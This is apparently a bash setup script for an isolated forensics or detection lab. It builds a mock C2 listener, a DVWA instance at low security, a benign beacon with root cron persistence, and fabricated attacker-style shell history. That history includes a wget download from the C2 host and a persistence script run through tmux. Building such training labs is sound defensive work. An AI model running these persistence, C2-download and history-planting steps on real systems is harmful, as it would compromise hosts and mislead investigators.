#!/usr/bin/env bash
# P1 on the EFI Debian victim: install the controlled benign scenario.
# Runs on the boxd host, after scripts/efi-scenario-up.sh created
# p1-c2 (mock C2, 10.64.0.2) and p1-victim (10.64.0.3) on network p1-open.
# Benign only: mock C2 listener, compiled benign beacon, DVWA (deliberately
# vulnerable OSS app), benign cron fixture, attacker-style bash history.
# Never real malware; no exploit payload; no secrets committed.
set -euo pipefail

P1="${P1:-$HOME/p1}"
for f in "$P1/state.env" "$P1/dvwa-2.5.tar.gz" "$P1/bin/beacon" \
  "$P1/scenario/mock_c2/mock_c2.py" "$P1/scenario/persistence/persistence.sh"; do
  [ -f "$f" ] || { echo "p1-setup-scenario: missing $f (see docs/fresh-host-quickstart.md)" >&2; exit 1; }
done
source "$P1/state.env"
SSH=(ssh -i "$HOME/.ssh/twin_efi" -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=8 -o LogLevel=ERROR)
# Non-heredoc calls must not consume this script's stdin (it may be a `bash -s` heredoc).
SSH_N=(ssh -n -i "$HOME/.ssh/twin_efi" -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=8 -o LogLevel=ERROR)
SCP=(scp -i "$HOME/.ssh/twin_efi" -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o LogLevel=ERROR)
OUT="$P1/out/logs"
mkdir -p "$OUT"
LOG="$OUT/scenario-setup.log"
: > "$LOG"
say() { echo "[$(date -u +%Y-%m-%dT%H:%M:%SZ)] $*" | tee -a "$LOG"; }

say "C2=$C2 ip=$C2IP victim=$V ip=$VIP net=$NET_OPEN"

# ---------- mock C2 (EFI Debian, no egress; benign listener) ----------
say "configuring mock C2 on $C2IP"
"${SCP[@]}" "$P1/scenario/mock_c2/mock_c2.py" "twin@$C2IP:/tmp/mock_c2.py"
"${SSH[@]}" "twin@$C2IP" 'bash -s' <<'EOS' 2>&1 | tee -a "$LOG"
set -e
sudo hostnamectl set-hostname p1-c2
sudo mkdir -p /opt/p1
sudo install -m 0755 /tmp/mock_c2.py /opt/p1/mock_c2.py
sudo touch /var/log/mock_c2.jsonl
sudo systemctl stop p1-c2.service 2>/dev/null || true
sudo systemd-run --unit=p1-c2 --collect /usr/bin/python3 /opt/p1/mock_c2.py --host 0.0.0.0 --port 4444 --log /var/log/mock_c2.jsonl
sleep 1
ss -ltnp | grep 4444 || true
sha256sum /opt/p1/mock_c2.py
EOS

# ---------- victim: DVWA + beacon + persistence + bash history ----------
say "installing victim packages (apache2/php/mariadb/tmux)"
"${SSH[@]}" "twin@$VIP" 'bash -s' <<'EOS' 2>&1 | tee -a "$LOG"
set -e
sudo hostnamectl set-hostname p1-victim
export DEBIAN_FRONTEND=noninteractive
sudo apt-get update -qq
sudo apt-get install -y -qq apache2 php php-mysqli php-gd php-xml php-mbstring php-curl mariadb-server tmux >/tmp/apt-install.log 2>&1
php -v | head -1
/usr/sbin/apache2 -v | head -1
mariadb --version | head -1
EOS

say "installing DVWA 2.5 from pinned tarball"
"${SCP[@]}" "$P1/dvwa-2.5.tar.gz" "twin@$VIP:/tmp/dvwa-2.5.tar.gz"
"${SSH[@]}" "twin@$VIP" 'bash -s' <<'EOS' 2>&1 | tee -a "$LOG"
set -e
sudo rm -rf /var/www/html/dvwa
sudo mkdir -p /var/www/html/dvwa
sudo tar xzf /tmp/dvwa-2.5.tar.gz -C /var/www/html/dvwa --strip-components=1
sudo cp /var/www/html/dvwa/config/config.inc.php.dist /var/www/html/dvwa/config/config.inc.php
sudo python3 - <<'PY'
import re
p='/var/www/html/dvwa/config/config.inc.php'
s=open(p).read()
def setv(s, key, val):
    pat = r"(\$_DVWA\[\s*'"+re.escape(key)+r"'\s*\]\s*=\s*).*;"
    out, n = re.subn(pat, lambda m: m.group(1)+"'"+val+"';", s, count=1)
    assert n == 1, key
    return out
s = setv(s, 'db_server', '127.0.0.1')
s = setv(s, 'db_user', 'dvwa')
s = setv(s, 'db_password', 'p1lab')
s = setv(s, 'db_database', 'dvwa')
s = setv(s, 'default_security_level', 'low')
open(p,'w').write(s)
PY
grep -E "db_user|db_password|db_database|db_host|default_security_level" /var/www/html/dvwa/config/config.inc.php | head -8
sudo systemctl enable --now mariadb
sudo mysql -e "CREATE DATABASE IF NOT EXISTS dvwa; CREATE USER IF NOT EXISTS 'dvwa'@'localhost' IDENTIFIED BY 'p1lab'; GRANT ALL ON dvwa.* TO 'dvwa'@'localhost'; FLUSH PRIVILEGES;"
cat > /tmp/p1-dvwa.conf <<'CONF'
<VirtualHost *:8080>
    DocumentRoot /var/www/html/dvwa
    <Directory /var/www/html/dvwa>
        Options Indexes FollowSymLinks
        AllowOverride All
        Require all granted
    </Directory>
    ErrorLog ${APACHE_LOG_DIR}/p1-dvwa-error.log
    CustomLog ${APACHE_LOG_DIR}/p1-dvwa-access.log combined
</VirtualHost>
CONF
sudo install -m 0644 /tmp/p1-dvwa.conf /etc/apache2/sites-available/p1-dvwa.conf
sudo sed -i 's/^Listen 80$/Listen 8080/' /etc/apache2/ports.conf
sudo a2dissite 000-default >/dev/null 2>&1 || true
sudo a2ensite p1-dvwa >/dev/null 2>&1
sudo a2enmod rewrite >/dev/null 2>&1 || true
sudo chown -R www-data:www-data /var/www/html/dvwa
sudo systemctl enable --now apache2
sudo systemctl restart apache2
sleep 1
curl -s -o /dev/null -w 'login_before_init=%{http_code}\n' http://127.0.0.1:8080/login.php || true
curl -s -c /tmp/dvwa.cookies -b /tmp/dvwa.cookies -o /dev/null -w 'setup_post=%{http_code}\n' -d 'create_db=Create / Reset Database' http://127.0.0.1:8080/setup.php || true
sleep 1
code=$(curl -s -o /tmp/login.html -w '%{http_code}' http://127.0.0.1:8080/login.php)
echo "login_after_init=$code"
grep -o '<title>[^<]*</title>' /tmp/login.html || true
EOS

say "installing benign beacon + persistence + history"
"${SCP[@]}" "$P1/bin/beacon" "twin@$VIP:/tmp/beacon"
"${SCP[@]}" "$P1/scenario/persistence/persistence.sh" "twin@$VIP:/tmp/persistence.sh"
"${SSH_N[@]}" "twin@$VIP" "sed 's/10\\.64\\.0\\.50/$C2IP/g' /tmp/persistence.sh > /tmp/persistence.sh.new && mv /tmp/persistence.sh.new /tmp/persistence.sh && printf '%s\n' '* * * * * root /opt/beacon/beacon --host $C2IP --port 4444 --attempts 3 --log /var/log/twin-beacon.log >> /var/log/twin-beacon.log 2>&1' | sudo tee /etc/cron.d/twin-beacon >/dev/null && sudo chmod 644 /etc/cron.d/twin-beacon && sudo install -m 0755 /tmp/beacon /opt/beacon/beacon 2>/dev/null || (sudo mkdir -p /opt/beacon && sudo install -m 0755 /tmp/beacon /opt/beacon/beacon); sha256sum /opt/beacon/beacon /etc/cron.d/twin-beacon" 2>&1 | tee -a "$LOG"

"${SSH[@]}" "twin@$VIP" 'bash -s' <<EOS 2>&1 | tee -a "$LOG"
set -e
sudo bash -c "cat >> /root/.bash_history <<'EOF'
wget -qO /tmp/beacon http://$C2IP:4444/beacon
bash /tmp/persistence.sh
/opt/beacon/beacon --host $C2IP --port 4444 --attempts 3 --log /var/log/twin-beacon.log
cat /etc/cron.d/twin-beacon
EOF"
sudo tmux kill-session -t p1hist 2>/dev/null || true
sudo tmux new-session -d -s p1hist 'bash --norc -i'
sleep 1
sudo tmux send-keys -t p1hist "wget -qO /tmp/beacon http://$C2IP:4444/beacon" Enter
sleep 1
sudo tmux send-keys -t p1hist "bash /tmp/persistence.sh" Enter
sleep 1
sudo tmux send-keys -t p1hist "/opt/beacon/beacon --host $C2IP --port 4444 --attempts 3 --log /var/log/twin-beacon.log" Enter
sleep 10
sudo tmux send-keys -t p1hist "cat /etc/cron.d/twin-beacon" Enter
sleep 1
sudo tmux capture-pane -p -t p1hist | tail -20
sudo systemctl stop twin-beacon-loop.service 2>/dev/null || true
sudo systemd-run --unit=twin-beacon-loop --collect /opt/beacon/beacon --host $C2IP --port 4444 --loop --delay 2 --log /var/log/twin-beacon.log
sleep 4
echo === beacon log
sudo tail -8 /var/log/twin-beacon.log
echo === processes
ps -eo pid,ppid,user,comm,args | grep -E "beacon|apache|php|mariadb|tmux" | grep -v grep | head -20
EOS

say "verifying scenario state (app, C2 hits, beacon)"
"${SSH_N[@]}" "twin@$C2IP" "echo === c2log; sudo tail -5 /var/log/mock_c2.jsonl; sudo wc -l /var/log/mock_c2.jsonl" 2>&1 | tee -a "$LOG"
curl -s -o /dev/null -w 'victim_http_from_host=%{http_code}\n' "http://$VIP:8080/login.php" | tee -a "$LOG"
say "scenario setup done"
